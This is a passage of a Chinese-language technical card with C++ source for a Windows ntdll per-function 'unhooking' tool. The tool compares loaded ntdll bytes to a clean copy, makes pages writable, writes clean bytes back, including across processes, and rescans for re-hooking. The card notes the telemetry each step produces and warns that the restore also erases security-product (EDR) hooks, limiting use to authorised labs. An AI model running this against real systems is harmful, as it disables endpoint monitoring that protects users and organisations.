                                         const std::vector<std::pair<uint32_t, uint32_t>>& codeSections,
                                         uint32_t maxSpanBytes) {
    std::vector<SpanSpec> out;
    for (size_t i = 0; i < sortedRvas.size(); ++i) {
        uint32_t rva = sortedRvas[i], secEnd = 0; bool found = false;
        // 找当前 RVA 所属可执行节并取节尾，防止最后一个导出跨进非代码区或下一节
        for (const auto& sec : codeSections) {
            if (rva >= sec.first && rva < sec.second) { secEnd = sec.second; found = true; break; }
        }
        if (!found) continue;
        uint32_t limit = secEnd;
        // 下一不同导出地址若在本节内则以其为右端截断（同地址别名已去重，不会得出 0 长度）
        if (i + 1 < sortedRvas.size() && sortedRvas[i + 1] < secEnd) limit = sortedRvas[i + 1];
        uint32_t len = limit - rva;
        if (!len || len > maxSpanBytes) continue;  // 异常大间隙跳过，不无限分配
        out.push_back({rva, len});
    }
    return out;
}
// buildAllSpans：把 codeByName 按 RVA 分组得到带名字列表的全部候选代码区间（按 RVA 升序）。
std::vector<FunctionSpan> buildAllSpans(const PeInfo& cleanPe, const std::map<std::string, uint32_t>& codeByName) {
    std::map<uint32_t, std::vector<std::string>> byRva;
    for (const auto& kv : codeByName) byRva[kv.second].push_back(kv.first);
    std::vector<uint32_t> rvas; std::vector<std::pair<uint32_t, uint32_t>> codeSections;
    for (const auto& kv : byRva) rvas.push_back(kv.first);
    for (const auto& s : cleanPe.sections) {
        if (!(s.Characteristics & IMAGE_SCN_MEM_EXECUTE)) continue;
        uint64_t start = s.VirtualAddress, span = std::max<uint32_t>(s.VirtualSize, s.SizeOfRawData);
        uint64_t end = std::min<uint64_t>(start + span, cleanPe.sizeOfImage);
        if (end > start) codeSections.push_back({static_cast<uint32_t>(start), static_cast<uint32_t>(end)});
    }
    std::sort(codeSections.begin(), codeSections.end());
    std::vector<SpanSpec> specs = computeSpanLengths(rvas, codeSections, static_cast<uint32_t>(kMaxSpanBytes));
    std::vector<FunctionSpan> all;
    for (const auto& sp : specs) all.push_back({sp.rva, sp.len, byRva[sp.rva]});
    return all;
}
// selectFunctionSpans：按 "*" 或导出名集合选择区间并去重、按 RVA 排序；名字不存在于非转发代码导出抛 E_VERIFY(3)。
std::vector<FunctionSpan> selectFunctionSpans(const std::vector<FunctionSpan>& allSpans, const std::string& functionList) {
    std::map<std::string, size_t> byName;
    for (size_t i = 0; i < allSpans.size(); ++i)
        for (const auto& n : allSpans[i].names) byName[n] = i;
    std::set<size_t> chosen;  // std::set 自动去重并按下标升序，等价于按区间 RVA 升序
    if (functionList == "*") for (size_t i = 0; i < allSpans.size(); ++i) chosen.insert(i);
    else {
        std::vector<std::string> names;
        validFunctionList(functionList, &names);
        for (const auto& n : names) {
            auto it = byName.find(n);
            if (it == byName.end())
                throw CardError(3, "E_VERIFY", "function_list name not in clean non-forwarder code exports: " + n.substr(0, 64));
            chosen.insert(it->second);  // NtFoo 与 ZwFoo 同址时映射同一 index，只选中一次
        }
    }
    std::vector<FunctionSpan> selected;
    for (size_t idx : chosen) selected.push_back(allSpans[idx]);
    return selected;
}
```
条件：见卡头前提；`computeSpanLengths` 输入 `sortedRvas` 必须已去重升序（`std::map` 键天然满足）；节区间按 `[start, end)` 半开表示。
检测/噪声：纯内存 map/sort 运算，不访问目标内存、不调用系统 API；不产生独立遥测，结果供扫描与恢复使用。

### 11. 重定位表解析与按目标基址换算期望字节

本段解析干净侧 `.reloc` 中的 `IMAGE_REL_BASED_DIR64` 槽位（跳过 `ABSOLUTE` 填充项，遇到其他类型即拒绝而不猜测），并对每个候选函数区间从干净源取字节后修正重定位指针。期望字节修正公式统一为 `stored - cleanSlideBase + targetBase`：映像视图的 `cleanSlideBase` 是干净视图基址，原始文件映射的 `cleanSlideBase` 是 PE `ImageBase`。

重定位槽即使横跨相邻两函数的边界，也只把落在本函数 `[rva, rva+len)` 内的那部分字节写入结果，既不会写进相邻函数区间，也不会因基址不同产生假差异。
```cpp
// ntdll逐函数脱钩恢复.cpp 第 11/14 段：重定位表解析与按目标基址换算期望字节
// collectDir64Relocs：解析干净侧 .reloc 并返回升序去重的 DIR64 槽位 RVA；块长度或未知重定位类型异常抛 E_VERIFY(3)。
std::vector<uint32_t> collectDir64Relocs(const CleanView& v, const PeInfo& pe) {
    std::vector<uint32_t> slots;
    if (!pe.relocRva || !pe.relocSize) return slots;
    SIZE_T pos = 0;
    while (pos < pe.relocSize) {
        if (pos + sizeof(IMAGE_BASE_RELOCATION) > pe.relocSize)
            throw CardError(3, "E_VERIFY", "truncated relocation block header");
        uint32_t blockRva = pe.relocRva + static_cast<uint32_t>(pos);
        const BYTE* bp = cleanPtr(v, pe, blockRva, sizeof(IMAGE_BASE_RELOCATION));
        if (!bp) throw CardError(3, "E_VERIFY", "relocation block header unreadable");
        IMAGE_BASE_RELOCATION b{}; std::memcpy(&b, bp, sizeof(b));
        if (b.SizeOfBlock < sizeof(IMAGE_BASE_RELOCATION) || (b.SizeOfBlock % 4) != 0 ||
            static_cast<uint64_t>(pos) + b.SizeOfBlock > pe.relocSize)
            throw CardError(3, "E_VERIFY", "invalid relocation block SizeOfBlock");
        for (SIZE_T off = sizeof(IMAGE_BASE_RELOCATION); off < b.SizeOfBlock; off += 2) {
            uint64_t entryRva = static_cast<uint64_t>(blockRva) + off;
            if (entryRva + 2 > 0x100000000ULL) throw CardError(3, "E_VERIFY", "relocation entry RVA overflow");
            const BYTE* ep = cleanPtr(v, pe, static_cast<uint32_t>(entryRva), 2);
            if (!ep) throw CardError(3, "E_VERIFY", "relocation entry unreadable");
            uint16_t raw = readU16(ep), type = static_cast<uint16_t>(raw >> 12);
            if (type == 0) continue;  // IMAGE_REL_BASED_ABSOLUTE：对齐填充，无重定位含义
            if (type != IMAGE_REL_BASED_DIR64)
                throw CardError(3, "E_VERIFY", "unsupported relocation type for x64 image");
            uint64_t slotRva = static_cast<uint64_t>(b.VirtualAddress) + (raw & 0x0FFF);
            if (slotRva + 8 > pe.sizeOfImage) throw CardError(3, "E_VERIFY", "relocation slot outside SizeOfImage");
            slots.push_back(static_cast<uint32_t>(slotRva));
        }
        pos += b.SizeOfBlock;
    }
    std::sort(slots.begin(), slots.end());
    slots.erase(std::unique(slots.begin(), slots.end()), slots.end());
    return slots;
}
// adjustRelocatedValue：无符号模 2^64 计算 stored - cleanSlideBase + targetBase；正/负滑动差均安全回绕，无需分支。
uint64_t adjustRelocatedValue(uint64_t stored, uint64_t cleanSlideBase, uint64_t targetBase) {
    return stored - cleanSlideBase + targetBase;
}
// expectedSpanBytes：取干净源 [rva, rva+len) 字节并套用目标基址重定位修正，返回期望出现在目标处的函数区间字节。
std::vector<BYTE> expectedSpanBytes(const CleanView& v, const PeInfo& pe,
                                    const std::vector<uint32_t>& relocs,
                                    uint32_t rva, uint32_t len, uint64_t targetBase) {
    const BYTE* src = cleanPtr(v, pe, rva, len);
    if (!src) throw CardError(3, "E_VERIFY", "function span outside clean view");
    std::vector<BYTE> out(src, src + len);
    uint64_t cleanSlide = v.isImageView ? reinterpret_cast<uint64_t>(v.base) : pe.preferredBase;
    uint32_t floorRva = rva > 8 ? rva - 8 : 0;  // 8 字节槽可能起于函数起点前 7 字节内
    auto it = std::lower_bound(relocs.begin(), relocs.end(), floorRva);
    while (it != relocs.end() && static_cast<uint64_t>(*it) < static_cast<uint64_t>(rva) + len) {
        uint32_t slot = *it;
        const BYTE* rp = cleanPtr(v, pe, slot, 8);
        if (!rp) throw CardError(3, "E_VERIFY", "relocation slot bytes outside clean view");
        uint64_t stored = 0; std::memcpy(&stored, rp, 8);
        uint64_t adjusted = adjustRelocatedValue(stored, cleanSlide, targetBase);
        BYTE enc[8]{}; std::memcpy(enc, &adjusted, 8);  // x64 小端字节序，按索引直接对应字节偏移
        uint64_t lo = std::max<uint64_t>(slot, rva);
        uint64_t hi = std::min<uint64_t>(static_cast<uint64_t>(slot) + 8, static_cast<uint64_t>(rva) + len);
        for (uint64_t x = lo; x < hi; ++x) out[static_cast<size_t>(x - rva)] = enc[x - slot];
        ++it;
    }
    return out;
}
```
条件：见卡头前提；只支持 x64 常见的 `ABSOLUTE` 与 `DIR64` 重定位类型，遇到其他类型直接以 `E_VERIFY`(3) 拒绝；干净源视图在 `CleanView` 生命周期内保持已映射只读。
检测/噪声：纯本地内存读取与算术运算，不访问目标进程、不改保护；无独立遥测事件。

### 12. 逐函数比较备份、页保护翻转写回与失败回滚

本段用 `scanDirty` 一次完成「读取目标原字节（作备份）+ 计算期望干净字节 + 统计差异字节」，保证后续写回用的备份与判断依据来自同一快照。`restoreDirty` 先收集所有差异函数覆盖的页集合及各自原始保护并确认页为已提交的 `MEM_IMAGE`（拒绝 `PAGE_GUARD`），再改 `PAGE_EXECUTE_READWRITE`、写回干净字节、逐页还原原保护并 `FlushInstructionCache`。

失败回滚边界：改保护失败回滚已改页保护；写入失败先按逆序把已写函数写回备份字节（此时页仍是可写状态），再恢复所有已改页保护。保护还原阶段失败只重试还原保护，不把已恢复的字节改回旧钩子字节。
```cpp
// ntdll逐函数脱钩恢复.cpp 第 12/14 段：逐函数比较备份、页保护翻转写回与失败回滚
// DirtyItem：一个有差异的函数区间及其写回前原字节备份 before 与目标干净字节 clean。
struct DirtyItem { uint32_t rva, len; std::vector<BYTE> before, clean; };
// scanDirty：对 spans 逐函数读取目标字节并与重定位修正后的期望字节比较；输出 dirtyOut（含备份）与 diffBytesOut，返回差异区间数。
size_t scanDirty(const Target& t, const CleanView& clean, const PeInfo& cleanPe,
                 const std::vector<uint32_t>& relocs, const std::vector<FunctionSpan>& spans,
                 std::vector<DirtyItem>& dirtyOut, uint64_t& diffBytesOut) {
    dirtyOut.clear(); diffBytesOut = 0;
    for (const auto& sp : spans) {
        uint64_t addr = t.ntdllBase + sp.rva;
        std::vector<BYTE> before(sp.len);
        readBytes(t, addr, before.data(), before.size());  // 内部拒绝非提交、NOACCESS 与 PAGE_GUARD 页
        std::vector<BYTE> want = expectedSpanBytes(clean, cleanPe, relocs, sp.rva, sp.len, t.ntdllBase);
        uint64_t spanDiff = 0;
        for (size_t i = 0; i < sp.len; ++i) if (before[i] != want[i]) ++spanDiff;
        if (spanDiff) {
            dirtyOut.push_back({sp.rva, sp.len, std::move(before), std::move(want)});
            diffBytesOut += spanDiff;
        }
    }
    return dirtyOut.size();
}
// PageRecord：记录一个涉及页的页对齐基址、原始保护值与当前是否仍处于被改保护状态。
struct PageRecord { uint64_t base; DWORD origProtect; bool changed; };
// rollbackWritePhase：写回/改保护失败时的无抛出回滚；逆序写回前 writtenCount 个函数的原字节，并恢复所有已改页保护。
void rollbackWritePhase(const Target& t, const std::vector<DirtyItem>& dirty, size_t writtenCount,
                        const std::vector<PageRecord>& pages, SIZE_T pageSize) {
    for (size_t i = writtenCount; i > 0; --i)
        writeBytes(t, t.ntdllBase + dirty[i - 1].rva, dirty[i - 1].before.data(), dirty[i - 1].len);
    for (const auto& p : pages)
        if (p.changed) { DWORD oldTmp = 0; protectPages(t, p.base, pageSize, p.origProtect, oldTmp); }
    if (writtenCount) {
        uint64_t lo = dirty[0].rva, hi = 0;
        for (size_t i = 0; i < writtenCount; ++i) { lo = std::min<uint64_t>(lo, dirty[i].rva); hi = std::max<uint64_t>(hi, static_cast<uint64_t>(dirty[i].rva) + dirty[i].len); }
        FlushInstructionCache(t.process, reinterpret_cast<const void*>(t.ntdllBase + lo), static_cast<SIZE_T>(hi - lo));
    }
}
// restoreDirty：对 dirty 列表按页集合翻转为 RWX、写回 clean、逐页还原 origProtect 并刷缓存；返回写入总字节数，失败回滚后抛出。
size_t restoreDirty(const Target& t, const std::vector<DirtyItem>& dirty) {
    if (dirty.empty()) return 0;  // 无差异时不调用任何 VirtualProtect(Ex)，保持幂等与最小扰动
    SYSTEM_INFO si{}; GetSystemInfo(&si); SIZE_T pageSize = si.dwPageSize;
    std::set<uint64_t> pageSet;
    for (const auto& d : dirty) {
        uint64_t start = t.ntdllBase + d.rva, end = start + d.len;
        for (uint64_t pg = (start / pageSize) * pageSize; pg < end; pg += pageSize) {
            pageSet.insert(pg);
            if (pg + pageSize < pg) break;  // 防 uint64 地址回绕导致死循环
        }
    }
    std::vector<PageRecord> pages;
    for (uint64_t pg : pageSet) {
        MEMORY_BASIC_INFORMATION mbi{};
        if (!queryMem(t, pg, mbi) || mbi.State != MEM_COMMIT || mbi.Type != MEM_IMAGE ||
            (mbi.Protect & (PAGE_NOACCESS | PAGE_GUARD)))
            throw CardError(3, "E_VERIFY", "target span page is not committed image memory or is guarded");
        pages.push_back({pg, mbi.Protect, false});
    }
    // 阶段 A：先记录备份/干净字节已完成，再把涉及页改为 PAGE_EXECUTE_READWRITE
    for (size_t i = 0; i < pages.size(); ++i) {
        DWORD oldP = 0;
        if (!protectPages(t, pages[i].base, pageSize, PAGE_EXECUTE_READWRITE, oldP)) {
            DWORD e = GetLastError();  // 回滚前先保存错误码，后续 API 会覆盖线程 LastError
            rollbackWritePhase(t, dirty, 0, pages, pageSize);
            throw makeWin32Error(e, "VirtualProtect(Ex) PAGE_EXECUTE_READWRITE");
        }
        pages[i].changed = true;
    }
    // 阶段 B：本进程 memcpy、跨进程 WriteProcessMemory 写回各函数区间；中途失败逆序回滚已写部分
    size_t written = 0; uint64_t totalBytes = 0;
    for (size_t k = 0; k < dirty.size(); ++k) {
        if (!writeBytes(t, t.ntdllBase + dirty[k].rva, dirty[k].clean.data(), dirty[k].len)) {
            DWORD e = GetLastError();
            rollbackWritePhase(t, dirty, written, pages, pageSize);
            throw makeWin32Error(e, "write function bytes");
        }
        written = k + 1; totalBytes += dirty[k].len;
    }
    // 阶段 C：逐页恢复各自原保护（失败重试一次，不逆转已恢复干净字节），最后统一 FlushInstructionCache
    bool protOk = true; DWORD protErr = 0;
    for (auto& p : pages) {
        DWORD oldP = 0;
        if (!protectPages(t, p.base, pageSize, p.origProtect, oldP) &&
            !protectPages(t, p.base, pageSize, p.origProtect, oldP)) {
            protOk = false; protErr = GetLastError();
            emitLog(2, "WARN", "protect.restore_failed", 4, "page protection restore failed after retry");
            continue;
        }
        p.changed = false;
    }
    uint64_t lo = dirty[0].rva, hi = 0;
    for (const auto& d : dirty) { lo = std::min<uint64_t>(lo, d.rva); hi = std::max<uint64_t>(hi, static_cast<uint64_t>(d.rva) + d.len); }
    BOOL flushed = FlushInstructionCache(t.process, reinterpret_cast<const void*>(t.ntdllBase + lo), static_cast<SIZE_T>(hi - lo));
    if (!protOk) throw makeWin32Error(protErr, "restore original page protection");
    if (!flushed) throw makeWin32Error(GetLastError(), "FlushInstructionCache");
    return static_cast<size_t>(totalBytes);
}
```
条件：见卡头前提；调用前须确认目标区间均非 `PAGE_GUARD`（`scanDirty` 已检查，跨页恢复前又核对 `MEM_IMAGE` 与保护位）；并发线程可能观察到写入瞬间的非原子状态，须在低并发/已静止靶场进程使用。
检测/噪声：涉及页产生 `RX/RWX → RWX（写窗口）→ 原保护` 的 `VirtualProtect`/`VirtualProtectEx`（`NtProtectVirtualMemory`）翻转，写时复制使被改 `MEM_IMAGE` 共享页转为进程私有页；`FlushInstructionCache` 与批量写回形成短时密集序列；跨进程模式叠加 `WriteProcessMemory` 跨进程写事件。

### 13. 多轮循环重装校验与离线纯函数自检

本段实现 `runVerifyLoop`：第 1 轮立即扫描并恢复差异，第 2 轮起先按 `--round-delay-ms` 等待再扫描，发现差异重现记 `verify.rehook` 并累加 `rehookDetections` 后重新恢复；每轮恢复后立刻再 `scanDirty` 确认差异为 0，否则抛 `E_VERIFY`(3)。`runPureSelftest` 用合成数据直接调用生产函数 `computeSpanLengths`、`isForwarderRva`、`validFunctionList`、`selectFunctionSpans` 与 `adjustRelocatedValue` 做断言，不触碰 `ntdll` 内存。

自检断言覆盖节尾截断（最后一个节内导出不被下一节地址拉长）、转发导出判定、别名合并去重与重定位滑动公式，失败统一退出 3。
```cpp
// ntdll逐函数脱钩恢复.cpp 第 13/14 段：多轮循环重装校验与离线纯函数自检
// LoopTotals：多轮校验汇总计数，供 unhook.done 日志与 stdout 摘要使用。
struct LoopTotals { size_t initialDirty = 0, rehookDetections = 0; uint64_t bytesWritten = 0; };
// runVerifyLoop：执行 verifyRounds 轮「间隔等待（第 2 轮起）→ 扫描/恢复 → 即刻复扫为 0」，识别并计数循环重装钩子。
LoopTotals runVerifyLoop(const RuntimeConfig& cfg, const Target& t, const CleanView& clean,
                         const PeInfo& cleanPe, const std::vector<uint32_t>& relocs,
                         const std::vector<FunctionSpan>& spans) {
    LoopTotals totals;
    for (uint32_t round = 1; round <= cfg.verifyRounds; ++round) {
        if (round > 1 && cfg.roundDelayMs > 0) {
            ULONGLONG t0 = GetTickCount64(); Sleep(cfg.roundDelayMs);
            ULONGLONG elapsed = GetTickCount64() - t0;
            emitLog(0, "DEBUG", "verify.wait", 0, "interval wait between verification rounds", "", -1, static_cast<long long>(elapsed));
        }
        std::vector<DirtyItem> dirty, postDirty; uint64_t diffBytes = 0, postDiffBytes = 0;
        size_t dirtyCount = scanDirty(t, clean, cleanPe, relocs, spans, dirty, diffBytes);
        size_t roundBytes = 0;
        if (round == 1) {
            totals.initialDirty = dirtyCount;
            emitLog(1, "INFO", "integrity.before", 0,
                    "initial comparison: selected_spans=" + std::to_string(spans.size()) +
                    " dirty_spans=" + std::to_string(dirtyCount) +
                    " diff_bytes=" + std::to_string(diffBytes), "", static_cast<long long>(diffBytes));
        } else if (dirtyCount) {
            ++totals.rehookDetections;
            emitLog(2, "WARN", "verify.rehook", 0,
                    "differences reappeared between rounds (possible re-hook): dirty_spans=" +
                    std::to_string(dirtyCount) + " diff_bytes=" + std::to_string(diffBytes), "", static_cast<long long>(diffBytes));
        }
        if (dirtyCount) roundBytes = restoreDirty(t, dirty);
        totals.bytesWritten += roundBytes;
        size_t postCount = scanDirty(t, clean, cleanPe, relocs, spans, postDirty, postDiffBytes);
        if (postCount) throw CardError(3, "E_VERIFY", "post-restore scan still finds differing bytes");
        emitLog(1, "INFO", "round.verified", 0,
                "round " + std::to_string(round) + "/" + std::to_string(cfg.verifyRounds) +
                " verified: dirty_before=" + std::to_string(dirtyCount) +
                " bytes_restored=" + std::to_string(roundBytes) + " dirty_after=0", "",
                static_cast<long long>(roundBytes));
    }
    return totals;
}
// requireLab：自检断言辅助；条件不成立抛 E_VERIFY(3)，不依赖会被 /O2 或 NDEBUG 移除的 assert 宏。
void requireLab(bool cond, const std::string& what) {
    if (!cond) throw CardError(3, "E_VERIFY", "selftest assertion failed: " + what);
}
// runPureSelftest：对长度截断、转发过滤、名单校验、同址别名去重和重定位公式做纯内存断言；失败抛 E_VERIFY(3)。
void runPureSelftest() {
    std::vector<std::pair<uint32_t, uint32_t>> secs = {{0x1000, 0x1080}, {0x2000, 0x2040}};
    std::vector<uint32_t> rvas = {0x1000, 0x1010, 0x1020, 0x2000};
    std::vector<SpanSpec> specs = computeSpanLengths(rvas, secs, 1024);
    requireLab(specs.size() == 4 && specs[0].len == 16 && specs[1].len == 16, "adjacent export lengths");
    requireLab(specs[2].len == 96, "last export clamped by section end instead of next section RVA");
    requireLab(specs[3].len == 64, "second section export length");
    requireLab(isForwarderRva(0x4F10, 0x4F00, 0x200) && !isForwarderRva(0x5200, 0x4F00, 0x200), "forwarder range check");
    std::vector<std::string> items;
    requireLab(validFunctionList("NtAlpha,ZwAlpha", &items) && items.size() == 2, "csv list parse");
    requireLab(validFunctionList("*", &items) && items.size() == 1, "star list parse");
    requireLab(!validFunctionList("", nullptr) && !validFunctionList("NtA,,NtB", nullptr) &&
               !validFunctionList("bad-name", nullptr) && !validFunctionList("1Bad", nullptr), "reject malformed lists");
    std::vector<FunctionSpan> fake = {{0x1000, 16, {"NtStub", "ZwStub"}}, {0x1010, 16, {"NtOther"}}};
    requireLab(selectFunctionSpans(fake, "ZwStub,NtStub").size() == 1, "Nt/Zw alias spans deduplicated");
    bool rejected = false;
    try { selectFunctionSpans(fake, "MissingExport"); }
    catch (const CardError& e) { rejected = (e.code == 3 && e.shortCode == "E_VERIFY"); }
    requireLab(rejected, "unknown function name rejected with E_VERIFY");
    uint64_t cleanSlide = 0x7FF000000000ULL, targetBase = 0x7FF800000000ULL, off = 0x12345ULL;
    requireLab(adjustRelocatedValue(cleanSlide + off, cleanSlide, targetBase) == targetBase + off, "relocated pointer formula");
}
```
条件：见卡头前提；`Sleep` 期间不持有任何锁或已改可写页（写回在上一轮已还原保护），`verify.wait` 只在 `DEBUG` 级别输出；离线自检不使用网络与文件。
检测/噪声：第 2 轮起的 `Sleep` 产生普通延迟执行等待；`verify.rehook` 与多轮 `scanDirty` 读取会形成周期性 `ReadProcessMemory`（跨进程时）与复扫时间窗，便于与 EDR 周期自检/重挂钩遥测做时间线对齐。

### 14. 主流程 `run` 与统一异常映射入口 `main`

本段按清单调用链顺序串起主流程：解析命令行与四层配置 → 取本地 `ntdll` 并解析原生映射指针 → 打开目标进程并读其 PE 头 → 获取并校验干净来源 → 解析两侧导出表并按名字配对 → 生成全量代码区间与名单选中区间 → 收集重定位表 → 分流 `--selftest` 只读报告或正式多轮恢复。正式模式在写入前发现 `eatMismatch` 或 `missing` 即拒绝；`main` 在最外层统一捕获 `CardError`、标准异常与未知异常并输出 `fatal` JSONL。

命名空间在 `main` 之前关闭，因此拼合所有 14 段后只有一个全局 `main` 入口。
```cpp
// ntdll逐函数脱钩恢复.cpp 第 14/14 段：主流程 run 与统一异常映射入口 main
// run：主流程编排；返回 0 成功，其他退出码通过抛 CardError 交由 main 映射。全程由栈上 RAII 负责关闭句柄与卸载干净视图。
int run(int argc, char** argv) {
    Options o = parseArgs(argc, argv);
    if (o.help) { usage(); return 0; }  // --help 不读配置、不打开目标进程
    RuntimeConfig cfg = loadConfig(o);
    HMODULE localNtdll = GetModuleHandleW(L"ntdll.dll");  // 清单首步：取本进程已加载 ntdll 句柄与 NT 函数解析来源
    if (!localNtdll) throw CardError(2, "E_INTERNAL", "GetModuleHandleW(L\"ntdll.dll\") failed");
    NtApi api = resolveNtApi(localNtdll);
    Target target; openTarget(cfg, target);
    PeInfo targetPe = readTargetPe(target); target.ntdllSize = targetPe.sizeOfImage;
    CleanView clean; PeInfo cleanPe; std::string usedSource;
    acquireCleanSource(cfg, api, targetPe, clean, cleanPe, usedSource);
    // 解析两份导出表并按名字配对；配对核查同时检查 EAT 名字缺失与 RVA 偏离
    ExportSummary cleanExp = parseCleanExports(clean, cleanPe);
    ExportSummary targetExp = parseTargetExports(target, targetPe);
    PairCheck pc = pairCheckExports(cleanExp, targetExp);
    std::vector<FunctionSpan> allSpans = buildAllSpans(cleanPe, cleanExp.codeByName);
    std::vector<FunctionSpan> selected = selectFunctionSpans(allSpans, cfg.functionList);
    if (selected.empty()) throw CardError(3, "E_VERIFY", "selected function span set is empty");
    std::vector<uint32_t> relocs = collectDir64Relocs(clean, cleanPe);
    if (cfg.selftest) {
        // 只读自检：不调用 VirtualProtect(Ex)、不写目标内存；dirty_spans 是观察结果而非退出失败条件
        runPureSelftest();
        std::vector<DirtyItem> dirty; uint64_t diffBytes = 0;
        size_t dirtyCount = scanDirty(target, clean, cleanPe, relocs, selected, dirty, diffBytes);
        emitLog(1, "INFO", "integrity.scan", 0,
                "read-only scan: source=" + usedSource + " selected_spans=" + std::to_string(selected.size()) +
                " dirty_spans=" + std::to_string(dirtyCount) + " diff_bytes=" + std::to_string(diffBytes) +
                " eat_mismatch=" + std::to_string(pc.eatMismatch), "", static_cast<long long>(diffBytes));
        emitLog(1, "INFO", "selftest.ok", 0, "offline assertions and read-only ntdll comparison passed; writes=0");
        std::printf("selftest ok: source=%s code_exports=%zu selected_spans=%zu dirty_spans=%zu "
                    "diff_bytes=%llu forwarder_skipped=%u noncode_skipped=%u eat_mismatch=%u "
                    "missing_exports=%u writes=0\n",
                    usedSource.c_str(), cleanExp.codeByName.size(), selected.size(), dirtyCount,
                    static_cast<unsigned long long>(diffBytes), cleanExp.forwardedSkipped,
                    cleanExp.nonCodeSkipped, pc.eatMismatch, pc.missing);
        return 0;
    }
    // 正式恢复：EAT 表项 RVA 不一致或名字缺失时不做函数体写回，防止修错地址或掩盖 EAT 钩子
    if (pc.eatMismatch || pc.missing)
        throw CardError(3, "E_VERIFY", "loaded EAT RVA/name differs from clean ntdll; function byte restore refuses to write");
    LoopTotals totals = runVerifyLoop(cfg, target, clean, cleanPe, relocs, selected);
    emitLog(1, "INFO", "unhook.done", 0,
            "per-function restore verified: rounds=" + std::to_string(cfg.verifyRounds) +
            " rehook_detections=" + std::to_string(totals.rehookDetections) +
            " bytes_written=" + std::to_string(totals.bytesWritten), "",
            static_cast<long long>(totals.bytesWritten));
    std::printf("restore ok: source=%s selected_spans=%zu initial_dirty=%zu rehook_detections=%zu "
                "bytes_written=%llu final_dirty=0\n",
                usedSource.c_str(), selected.size(), totals.initialDirty, totals.rehookDetections,
                static_cast<unsigned long long>(totals.bytesWritten));
    return 0;
}
}  // namespace

// main：程序入口；调用 run 并分层捕获受控错误、标准异常与未知异常，写 fatal JSONL 并返回 D02 退出码 0–4。
int main(int argc, char** argv) {
    try {
        return run(argc, argv);
    } catch (const CardError& e) {
        // 受控错误：原样透传 code 与「shortCode: detail」，不打印地址或路径
        emitLog(3, "ERROR", "fatal", e.code, "operation aborted", e.shortCode + ": " + e.detail);
        return e.code;
    } catch (const std::exception&) {
        // 未预期标准异常统一归 E_INTERNAL(2)，不回显可能含本地路径的异常 what() 文本
        emitLog(3, "ERROR", "fatal", 2, "operation aborted", "E_INTERNAL: unexpected std::exception");
        return 2;
    } catch (...) {
        // 未知异常兜底：退出码 2，短码 E_INTERNAL
        emitLog(3, "ERROR", "fatal", 2, "operation aborted", "E_INTERNAL: unknown exception");
        return 2;
    }
}
```
条件：见卡头前提；`--selftest` 与正式恢复都在 `acquireCleanSource` 与 `peLayoutMatches` 版本核对通过后才会扫描函数区间；`guard` 性质由 `CleanView`/`Target` 析构自动承担，异常退出时先释放句柄与视图再由 `main` 输出 `fatal`。
检测/噪声：程序结束释放干净视图与远端进程句柄，不产生持久化或磁盘修改；`fatal` 按错误类别给出 rc=1–4 与 `err`（`E_*` 短码），成功路径最后一条 INFO 事件为 `selftest.ok` 或 `unhook.done`。

## 预期行为与失败分支

正常链路与清单行一一对应：`GetModuleHandleW(L"ntdll.dll")` 取已加载基址 → `NtOpenSection(\KnownDlls\ntdll.dll)` + `NtMapViewOfSection` 只读映射（`auto` 失败退回 `CreateFileW` + `CreateFileMappingW` + `MapViewOfFile`）→ 解析两侧导出表按名字配对并跳过转发/非可执行项 → 按地址去重排序计算函数长度并截断 → 重定位修正后逐函数比较，不同才 `VirtualProtect(Ex)(PAGE_EXECUTE_READWRITE)`、`memcpy`（本进程）/`WriteProcessMemory`（跨进程）、还原原页保护、`FlushInstructionCache` → 多轮延迟复扫捕获重装。

特别强调：**差异比较不区分钩子的归属**。在装有安全产品的机器上，合法 EDR 挂在 `ntdll` 上的用户态钩子与恶意 inline hook 一样表现为与干净源不同；一旦对相应函数执行恢复，**两类钩子会被一并抹除**。因此本卡只能在已授权隔离靶场或自建靶进程内运行，并在测试前对虚拟机做快照；生产环境排查时优先用 `--selftest` 只读比对定位差异，不要用写回模式清除安全产品的自有观测钩子。

| 场景 | 程序行为与预期结果 | 退出码 | 短码 / 关键日志 |
| --- | --- | --- | --- |
| `--help` | 打印用法到 `stdout`，不读配置、不打开进程、不映射视图 | 0 | `E_OK`，无 `config.loaded` |
| `--selftest`（纯函数断言 + 只读扫描） | 先验证节尾截断、转发过滤、名单语法、别名去重与重定位公式；再映射干净源做只读比对，`stdout` 输出 `selftest ok: source=... dirty_spans=<n> ... writes=0`；`dirty_spans > 0` 或 `eat_mismatch > 0` 仍正常报告 | 0 | `E_OK`（`integrity.scan`、`selftest.ok`）；结构损坏另见下方失败行 |
| 干净进程默认正式运行（`function_list="*"`，`target_pid=0`） | 首轮 `integrity.before` 显示 `dirty_spans=0`，不写内存、不改保护，后续轮次复扫均为 0 | 0 | `E_OK`（`integrity.before`、`round.verified`、`unhook.done`） |
| 部分导出被入口 inline hook / 函数体补丁改写 | 差异函数区间备份后与干净字节比对不同，只对涉及页翻转为 `PAGE_EXECUTE_READWRITE` 并写回干净字节，逐页还原保护并刷缓存；写后即刻复扫 `dirty_after=0` | 0 | `E_OK`（`integrity.before`、`round.verified`、`unhook.done`） |
| EDR/注入器周期性重装钩子 | 第 2 轮起延迟后复扫发现差异重现，记 `verify.rehook` WARN 并再次恢复；若最后一次恢复后即刻复扫为 0 则退出 0 但 `rehook_detections > 0`；若重装速度快到即刻复扫仍不一致则退出 3 | 0 或 3 | `E_OK`（含 `verify.rehook` WARN）或 `E_VERIFY`（`fatal`） |
| 干净源使用 `known` 且 `\KnownDlls\ntdll.dll` 权限拒绝 / 对象不存在 | 不回退文件源，直接按原生状态码失败退出 | 4 或 1 | `E_PERM`（`STATUS_ACCESS_DENIED`）或 `E_NOT_FOUND`（`0xC0000034`/`0xC000003A`） |
| 干净源使用 `auto` 且 KnownDlls 不可读或版本不符 | 首次失败记 `source.fallback` WARN，退回 System32 `CreateFileW` + `MapViewOfFile`；若文件源也不可用或版本不符，返回最后一次失败的码与短码 | 0（回退成功）或对应失败码 | `source.fallback` 后 `source.mapped: source=file`，或 `fatal` |
| System32 文件在 Windows 更新后比已加载 ntdll 新（待重启） | `peLayoutMatches` 检出 `TimeDateStamp`/`SizeOfImage`/节布局不一致；`file` 直接拒绝，`known` 不回退，均不写字节 | 3 | `E_VERIFY`（`fatal`）；应改用同 build 的 KnownDlls（`auto` 会优先命中） |
